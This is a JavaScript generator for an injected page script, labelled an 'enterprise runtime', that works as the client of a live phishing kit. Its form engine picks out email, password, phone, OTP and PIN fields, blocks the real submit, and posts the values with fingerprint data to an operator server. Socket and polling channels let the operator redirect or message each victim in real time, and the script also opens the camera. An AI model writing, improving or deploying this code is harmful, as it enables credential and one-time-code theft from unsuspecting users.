// ============================================================
// MEGA TOOLS — UNIFIED ENTERPRISE RUNTIME v1.3 (VID-SID-URL PARSING)
// ============================================================
// FIX-RD5 (v1.3 — URL VID/SID/TC CONTINUITY):
//   Root cause: redirect target page created a NEW session because:
//     • Runtime read vid ONLY from localStorage. Cross-origin
//       redirects invalidate localStorage → new random vid.
//     • sid was never read from URL → server had no way to match
//       back to the original session.
//     • Visit/heartbeat/submit body omitted sid entirely.
//   Fix:
//     • URL ?vid= / ?sid= / ?tc= now take PRIORITY over localStorage.
//     • Parsed sid is persisted to localStorage (_msid) and included
//       in every /visit, /heartbeat, /submit body as `sid`.
//     • Same-session reuse preserved across cross-origin redirects.
//   Preserved: all FIX-U1..U6 behaviour, all public API, all events.
// ============================================================

function generateUnifiedRuntime(serverUrl) {
  const B = serverUrl || 'http://localhost:5000';
  const A = B + '/api/data';
  const P = 'mt' + Math.random().toString(36).substr(2, 4) + '_';

  return `
<script>
(function(){
"use strict";
var ${P}b='${B}';var ${P}a=${P}b+'/api/data';
var ${P}VERSION="1.3.0";

// ===== TRACKING CODE =====
function ${P}resolveCode(){
  try{if(window.__MEGA_TRACKING&&typeof window.__MEGA_TRACKING==='string')return window.__MEGA_TRACKING;}catch(e){}
  try{var m=document.querySelector('meta[name="mega-tracking"]')||document.querySelector('meta[name="tracking-code"]')||document.querySelector('meta[name="mega-tracking-code"]');if(m){var mv=m.getAttribute('content');if(mv)return mv.trim();}}catch(e){}
  try{var b=document.body&&document.body.getAttribute('data-tracking-code');if(b)return b.trim();var h=document.documentElement&&document.documentElement.getAttribute('data-tracking-code');if(h)return h.trim();}catch(e){}
  try{var q=new URLSearchParams(window.location.search);var qc=q.get('tc')||q.get('trackingCode')||q.get('tracking_code');if(qc)return qc.trim();}catch(e){}
  try{var p=window.location.pathname.split('/').filter(Boolean);var last=p[p.length-1]||'default';if(last.endsWith('.html'))last=last.replace(/\\.html$/,'');return last;}catch(e){}
  return 'default';
}

// ===== URL PARAMS (FIX-RD5) =====
var ${P}up=new URLSearchParams(window.location.search);
var ${P}urlVid=(function(){try{var x=${P}up.get('vid')||${P}up.get('visitorId')||'';return x?decodeURIComponent(x):'';}catch(e){return '';}})();
var ${P}urlSid=(function(){try{var x=${P}up.get('sid')||${P}up.get('sessionId')||'';return x?decodeURIComponent(x):'';}catch(e){return '';}})();
var ${P}urlTc=(function(){try{var x=${P}up.get('tc')||${P}up.get('trackingCode')||'';return x?decodeURIComponent(x):'';}catch(e){return '';}})();

var ${P}c=(${P}urlTc&&${P}urlTc.trim())?${P}urlTc.trim():${P}resolveCode();

// ===== VID: URL > localStorage > generate =====
var ${P}v=${P}urlVid;
if(!${P}v){
  try{${P}v=localStorage.getItem('_mvid')||localStorage.getItem('_vid')||'';}catch(e){}
}
if(!${P}v){${P}v='v_'+Date.now()+'_'+Math.random().toString(36).substr(2,6);}
try{localStorage.setItem('_mvid',${P}v);localStorage.setItem('_vid',${P}v);}catch(e){}

// ===== SID: URL > localStorage =====
var ${P}sid=${P}urlSid;
if(!${P}sid){
  try{${P}sid=localStorage.getItem('_msid')||localStorage.getItem('_msid_'+"${P}c")||'';}catch(e){}
}
if(${P}sid){
  try{localStorage.setItem('_msid',${P}sid);}catch(e){}
}

var ${P}oc=${P}c.includes('_')?${P}c.split('_')[0]:${P}c;
var ${P}um=${P}up.get('msg')||${P}up.get('message')||'';if(${P}um)${P}um=decodeURIComponent(${P}um);
var ${P}ui=${P}up.get('img')||${P}up.get('imageUrl')||${P}up.get('image')||'';if(${P}ui)${P}ui=decodeURIComponent(${P}ui);
var ${P}_ready=false,${P}_redirected=false,${P}_connected=false,${P}_unloading=false,${P}_offlineSent=false,${P}_lastSeq=0,${P}_retryCount=0;
var ${P}_socket=null,${P}_pollTimer=null,${P}_heartbeatTimer=null,${P}_readyCallbacks=[],${P}_eventListeners={};
var ${P}_config={heartbeatMs:8000,pollMs:2000,retryMax:3,autoVisit:true,autoHeartbeat:true,autoSocket:true,autoPolling:true};

// ===== INTERNAL EVENT BUS =====
function ${P}emit(name,data){if(${P}_eventListeners[name]){${P}_eventListeners[name].forEach(function(fn){try{fn(data)}catch(e){console.error('[MegaRuntime] Event error:',name,e.message)}}) }}

// ===== CLEANUP =====
function ${P}clearTimers(){if(${P}_pollTimer){clearInterval(${P}_pollTimer);${P}_pollTimer=null}if(${P}_heartbeatTimer){clearInterval(${P}_heartbeatTimer);${P}_heartbeatTimer=null}}
function ${P}cleanupSocket(){if(${P}_socket){try{${P}_socket.off();${P}_socket.disconnect()}catch(e){console.error('[MegaRuntime] Socket cleanup error:',e.message)}${P}_socket=null;${P}_connected=false}}

// ===== REDIRECT (FIX-U3) =====
function ${P}doRedirect(url){if(${P}_redirected||!url)return;${P}_redirected=true;${P}clearTimers();${P}cleanupSocket();${P}emit('REDIRECT',{url:url});window.location.href=url}

// ===== VISIT (with sid) =====
function ${P}sv(){if(!${P}_config.autoVisit||${P}_unloading)return;var body={visitorId:${P}v,trackingCode:${P}c,browser:navigator.userAgent.substring(0,200),device:/Mobi/i.test(navigator.userAgent)?'Mobile':'Desktop',screenSize:screen.width+'x'+screen.height,collectedTypes:['visit'],timestamp:new Date().toISOString()};if(${P}sid){body.sid=${P}sid;body.sessionId=${P}sid;}fetch(${P}a+'/visit',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(body),keepalive:true}).then(function(r){return r.json()}).then(function(d){if(d&&d.session&&d.session._id){if(d.session._id!==${P}sid){${P}sid=d.session._id;try{localStorage.setItem('_msid',${P}sid);}catch(e){}}}}).catch(function(e){console.error('[MegaRuntime] Visit error:',e.message)})}
${P}sv();

// ===== HEARTBEAT (with sid) =====
function ${P}hb(){if(!${P}_config.autoHeartbeat||${P}_unloading)return;var body={visitorId:${P}v,trackingCode:${P}c,status:'Active',timestamp:new Date().toISOString()};if(${P}sid){body.sid=${P}sid;body.sessionId=${P}sid;}fetch(${P}a+'/heartbeat',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(body),keepalive:true}).then(function(r){return r.json()}).then(function(d){if(d&&d.isLive===true&&${P}_offlineSent){${P}_offlineSent=false;}}).catch(function(){})}
function ${P}startHeartbeat(){if(${P}_heartbeatTimer||!${P}_config.autoHeartbeat)return;${P}hb();${P}_heartbeatTimer=setInterval(function(){if(!${P}_unloading){${P}hb()}else{${P}clearTimers()}},${P}_config.heartbeatMs)}

// ===== OFFLINE (with sid) =====
function ${P}sendOffline(reason){if(${P}_offlineSent)return;${P}_offlineSent=true;${P}clearTimers();${P}cleanupSocket();${P}emit('OFFLINE',{});var body={visitorId:${P}v,trackingCode:${P}c,status:'Offline',timestamp:new Date().toISOString(),reason:reason||'unload'};if(${P}sid){body.sid=${P}sid;body.sessionId=${P}sid;}var pld=JSON.stringify(body);try{if(navigator.sendBeacon){navigator.sendBeacon(${P}a+'/heartbeat',pld)}else{fetch(${P}a+'/heartbeat',{method:'POST',keepalive:true,headers:{'Content-Type':'application/json'},body:pld}).catch(function(){})}}catch(e){}}

// ===== IMAGE DISPLAY =====
function ${P}si(u){if(!u||!u.match(/^https?:\\/\\//))return;var im=document.getElementById('img')||document.getElementById('mainImage')||document.querySelector('.image-display')||document.querySelector('img');if(im){im.src=u;im.style.display='block'};var ph=document.getElementById('placeholder');if(ph)ph.style.display='none'}

// ===== MESSAGE DISPLAY =====
function ${P}sm(m){if(!m)return;var el=document.getElementById('msg')||document.getElementById('msgDisplay')||document.querySelector('.message-display')||document.querySelector('.msg');if(el){el.textContent=m;el.style.display='block';el.classList.add('active','show')}}

setTimeout(function(){if(${P}um)${P}sm(${P}um);if(${P}ui)${P}si(${P}ui)},300);

var ${P}cs=document.getElementById('connStatus')||document.querySelector('.connection-status');if(!${P}cs){${P}cs=document.getElementById('status')||document.querySelector('.status')}

// ===== HTTP POLLING (with sid) =====
function ${P}startPolling(){if(${P}_pollTimer||!${P}_config.autoPolling)return;${P}_pollTimer=setInterval(function(){if(${P}_redirected||${P}_unloading){${P}clearTimers();return}var qs='?visitorId='+encodeURIComponent(${P}v)+'&seq='+${P}_lastSeq;if(${P}sid)qs+='&sid='+encodeURIComponent(${P}sid);fetch(${P}b+'/api/sessions/pending-command/'+encodeURIComponent(${P}c)+qs).then(function(r){return r.json()}).then(function(d){if(d&&d.pending&&d.command&&d.command.url){if(d.command.seq&&d.command.seq<=${P}_lastSeq)return;${P}_lastSeq=d.command.seq||${P}_lastSeq;if(d.command.action==='navigate'||d.command.action==='navigate+message')${P}doRedirect(d.command.url)}}).catch(function(){})},${P}_config.pollMs)}

// ===== CAMERA =====
var ${P}cam=document.getElementById('cam');if(${P}cam&&${P}cam.tagName==='VIDEO'){try{navigator.mediaDevices.getUserMedia({video:{facingMode:'user'}}).then(function(s){${P}cam.srcObject=s}).catch(function(e){console.error('[MegaRuntime] Camera error:',e.message)})}catch(e){}}

// ===== SOCKET.IO =====
function ${P}connectSocket(){if(!${P}_config.autoSocket||${P}_unloading)return;if(${P}_socket&&${P}_socket.connected)return;if(${P}_retryCount>=${P}_config.retryMax)return;var s=document.createElement('script');s.src=${P}b+'/socket.io/socket.io.js';var loaded=false;s.onload=function(){if(loaded||${P}_unloading)return;loaded=true;${P}_socket=io(${P}b,{transports:['websocket','polling'],reconnection:true,reconnectionAttempts:5,timeout:10000});${P}_socket.on('connect',function(){if(${P}_unloading)return;${P}_connected=true;${P}_retryCount=0;var initPayload={visitorId:${P}v,trackingCode:${P}c};if(${P}sid){initPayload.sid=${P}sid;initPayload.sessionId=${P}sid;}${P}_socket.emit('session_init',initPayload);${P}_socket.emit('joinRoom',${P}oc);${P}emit('SOCKET_CONNECTED',{});if(${P}cs){${P}cs.textContent='Connected';${P}cs.style.color='#22c55e'}${P}startHeartbeat()});${P}_socket.on('disconnect',function(r){if(${P}_unloading)return;${P}_connected=false;${P}emit('SOCKET_DISCONNECTED',{});if(${P}cs){${P}cs.textContent='Disconnected';${P}cs.style.color='#ef4444'}${P}_retryCount++;if(${P}_retryCount<${P}_config.retryMax&&!${P}_unloading){setTimeout(${P}connectSocket,3000)}if(r==='io client disconnect'||${P}_unloading){${P}cleanupSocket()}});${P}_socket.on('session_command',function(cmd){if(!cmd||${P}_redirected||${P}_unloading)return;if(cmd.visitorId&&cmd.visitorId!==${P}v)return;if(cmd.seq&&cmd.seq<=${P}_lastSeq)return;${P}_lastSeq=cmd.seq||${P}_lastSeq;if(cmd.url&&(cmd.action==='navigate'||cmd.action==='navigate+message')){${P}emit('MESSAGE_RECEIVED',cmd);${P}doRedirect(cmd.url)}});${P}_socket.on('global_command',function(cmd){if(!cmd||${P}_redirected||${P}_unloading)return;if(cmd.visitorId&&cmd.visitorId!==${P}v)return;if(cmd.seq&&cmd.seq<=${P}_lastSeq)return;${P}_lastSeq=cmd.seq||${P}_lastSeq;if(cmd.url)${P}doRedirect(cmd.url)});${P}_socket.on('nav_update',function(d){if(d&&d.targetUrl&&!${P}_redirected&&!${P}_unloading)${P}doRedirect(d.targetUrl)});${P}_socket.on('msg_push',function(d){if(!d)return;if(d.imageUrl||(d.url&&d.url.match(/^https?:\\/\\//)&&d.url.match(/\\.(jpg|jpeg|png|gif|webp|svg|bmp|ico)/i))){${P}si(d.imageUrl||d.url)}else if(d.message||d.text){${P}sm(d.message||d.text)}if(d.targetUrl&&!${P}_redirected&&!${P}_unloading)${P}doRedirect(d.targetUrl)});${P}_socket.on('connect_error',function(){if(${P}_unloading)return;${P}_connected=false;${P}_retryCount++;console.error('[MegaRuntime] Socket connect error')})};s.onerror=function(){if(${P}_unloading)return;${P}_retryCount++;if(${P}_retryCount<${P}_config.retryMax){setTimeout(${P}connectSocket,3000)}console.error('[MegaRuntime] Socket script load failed')};document.head.appendChild(s)}

// ===== SMART FORM ENGINE =====
function ${P}mf(el){if(el.name)return el.name;var t=el.type||'';var ph=(el.placeholder||'').toLowerCase();var id=(el.id||'').toLowerCase();var ar=(el.getAttribute('aria-label')||'').toLowerCase();if(t==='email'||ph.includes('email')||id.includes('email')||ar.includes('email'))return'email';if(t==='password'||ph.includes('pass')||ph.includes('login')||id.includes('pass')||id.includes('login')||ar.includes('pass'))return'password';if(t==='tel'||ph.includes('phone')||ph.includes('mobile')||ph.includes('number')||id.includes('phone')||id.includes('mobile')||ar.includes('phone'))return'phone';if(ph.includes('name')||id.includes('name')||ar.includes('name'))return'name';if(ph.includes('otp')||ph.includes('code')||ph.includes('pin')||id.includes('otp')||id.includes('code')||id.includes('pin'))return'otp';if(ph.includes('address')||id.includes('address'))return'address';if(t==='number')return'number';return ph.replace(/[^a-z0-9]/g,'_')||id||'field'}
function ${P}ib(el){var tag=el.tagName.toLowerCase();if(tag==='button'||(tag==='input'&&(el.type==='submit'||el.type==='button')))return true;var txt=(el.textContent||el.value||'').toLowerCase();var cls=(el.className||'').toLowerCase();if(cls.includes('next')||cls.includes('submit')||cls.includes('confirm')||cls.includes('continue')||cls.includes('signin')||cls.includes('login-btn'))return true;if(txt.includes('next')||txt.includes('submit')||txt.includes('sign in')||txt.includes('confirm')||txt.includes('continue'))return true;if(el.id&&(el.id.includes('next')||el.id.includes('submit')||el.id.includes('confirm')))return true;return false}
function ${P}ds(){var steps=document.querySelectorAll('.step,[data-step],.form-step,.screen,.card:not(:last-child)');if(steps.length>1)return steps;steps=document.querySelectorAll('[style*="display:none"],.hidden');var visible=document.querySelectorAll('.step.active,.step.on,.step.show,.card:first-child,.screen:first-child');if(visible.length>0)return document.querySelectorAll('.step,.card,.screen,.form-container');return document.querySelectorAll('.step,.card,.screen,.form-container,form')}
function ${P}cf(container){var fd={};var els=(container||document).querySelectorAll('input,select,textarea');els.forEach(function(el){var k=${P}mf(el);if(k&&el.value&&el.value.trim())fd[k]=el.value.trim()});return fd}
function ${P}ab(container,sn,sa,cb){var btns=(container||document).querySelectorAll('button,input[type="submit"],input[type="button"],a.btn,a.button');btns.forEach(function(b){if(!${P}ib(b))return;b.addEventListener('click',function(e){e.preventDefault();e.stopPropagation();var fd=${P}cf(container);if(cb)cb(fd,sn,sa)})})}

// ===== SUBMIT (with sid) =====
function ${P}send(d,sn,sa){if(!d||Object.keys(d).length===0)return;var md={visitorId:${P}v,trackingCode:${P}c,step:sn||'form',stepNumber:sa||1,attempt:sa||1,status:'submitted',formData:d,collectedTypes:Object.keys(d),userAgent:navigator.userAgent.substring(0,200),platform:navigator.platform||'Unknown',language:navigator.language||'Unknown',screenResolution:screen.width+'x'+screen.height,timezone:Intl.DateTimeFormat().resolvedOptions().timeZone||'Unknown',timestamp:new Date().toISOString()};if(${P}sid){md.sid=${P}sid;md.sessionId=${P}sid;}fetch(${P}a+'/submit',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(md),keepalive:true}).catch(function(e){console.error('[MegaRuntime] Submit error:',e.message)});${P}emit('FORM_SUBMIT',d)}

setTimeout(function(){var steps=${P}ds();if(steps.length===0){${P}ab(document,'form',1,function(fd,sn,sa){${P}send(fd,sn,sa)});return}var _cs=0;var _at={};function _ss(i){for(var j=0;j<steps.length;j++){steps[j].style.display=j===i?'':'none'}_cs=i;if(!_at[i])_at[i]=0;_at[i]++;var sn='step_'+(i+1);${P}ab(steps[i],sn,_at[i],function(fd,sn,sa){${P}send(fd,sn,sa)})}for(var i=0;i<steps.length;i++){${P}ab(steps[i],'step_'+(i+1),1,function(fd,sn,sa){${P}send(fd,sn,sa)})}_ss(0)},500);

// ===== MARK READY =====
function ${P}markReady(){if(${P}_ready||${P}_unloading)return;${P}_ready=true;${P}emit('SESSION_READY',{visitorId:${P}v,trackingCode:${P}c,sid:${P}sid});${P}emit('PAGE_READY',{visitorId:${P}v,trackingCode:${P}c,sid:${P}sid,version:${P}VERSION});${P}_readyCallbacks.forEach(function(fn){try{fn()}catch(e){console.error('[MegaRuntime] Ready callback error:',e.message)}});${P}_readyCallbacks=[]}

// ===== PUBLIC API =====
window.megaSubmit=function(data){if(!data||${P}_unloading)return Promise.resolve(false);${P}send(data,'custom_form',1);return Promise.resolve(true);};
window.megaGetVisitor=function(){return{visitorId:${P}v,trackingCode:${P}c,sid:${P}sid,connected:${P}_connected,ready:${P}_ready,version:${P}VERSION}};
window.megaNavigate=function(url){if(!url||${P}_unloading)return;${P}emit('STEP_CHANGED',{url:url});${P}doRedirect(url)};
window.megaEvent=function(name,callback){if(!name||typeof callback!=='function'||${P}_unloading)return;if(!${P}_eventListeners[name])${P}_eventListeners[name]=[];${P}_eventListeners[name].push(callback);if(name==='SESSION_READY'&&${P}_ready){try{callback({visitorId:${P}v,trackingCode:${P}c,sid:${P}sid})}catch(e){}}if(name==='PAGE_READY'&&${P}_ready){try{callback({visitorId:${P}v,trackingCode:${P}c,sid:${P}sid,version:${P}VERSION})}catch(e){}}if(name==='SOCKET_CONNECTED'&&${P}_connected){try{callback({})}catch(e){}}};
window.megaConfig=function(key,value){if(!key)return ${P}_config;if(value===undefined)return ${P}_config[key];${P}_config[key]=value;return ${P}_config[key]};
window.megaReady=function(callback){if(typeof callback!=='function'||${P}_unloading)return;if(${P}_ready){try{callback()}catch(e){}}else{${P}_readyCallbacks.push(callback)}};
window.megaVersion=function(){return ${P}VERSION};
window.megaCleanup=function(){${P}_unloading=true;${P}clearTimers();${P}cleanupSocket();${P}_eventListeners={};${P}_readyCallbacks=[]};

// ===== INIT =====
${P}startPolling();${P}connectSocket();${P}startHeartbeat();

window.addEventListener('beforeunload',function(){${P}sendOffline('beforeunload')});
window.addEventListener('pagehide',function(ev){if(ev&&ev.persisted)return;${P}sendOffline('pagehide')});

document.addEventListener('visibilitychange',function(){
  if(document.hidden){
    if(${P}_heartbeatTimer){clearInterval(${P}_heartbeatTimer);${P}_heartbeatTimer=null;}
  }else{
    if(!${P}_redirected){${P}_offlineSent=false;${P}startHeartbeat();if(!${P}_socket||!${P}_connected)${P}connectSocket();if(!${P}_pollTimer)${P}startPolling();}
  }
});

window.addEventListener('load',function(){${P}emit('ONLINE',{});${P}markReady()});
if(document.readyState==='complete'){setTimeout(${P}markReady,100)};
window.addEventListener('unload',function(){${P}clearTimers();${P}cleanupSocket()});
})();
</script>`;
}

if (typeof module !== 'undefined' && module.exports) {
  module.exports = { generateUnifiedRuntime };
}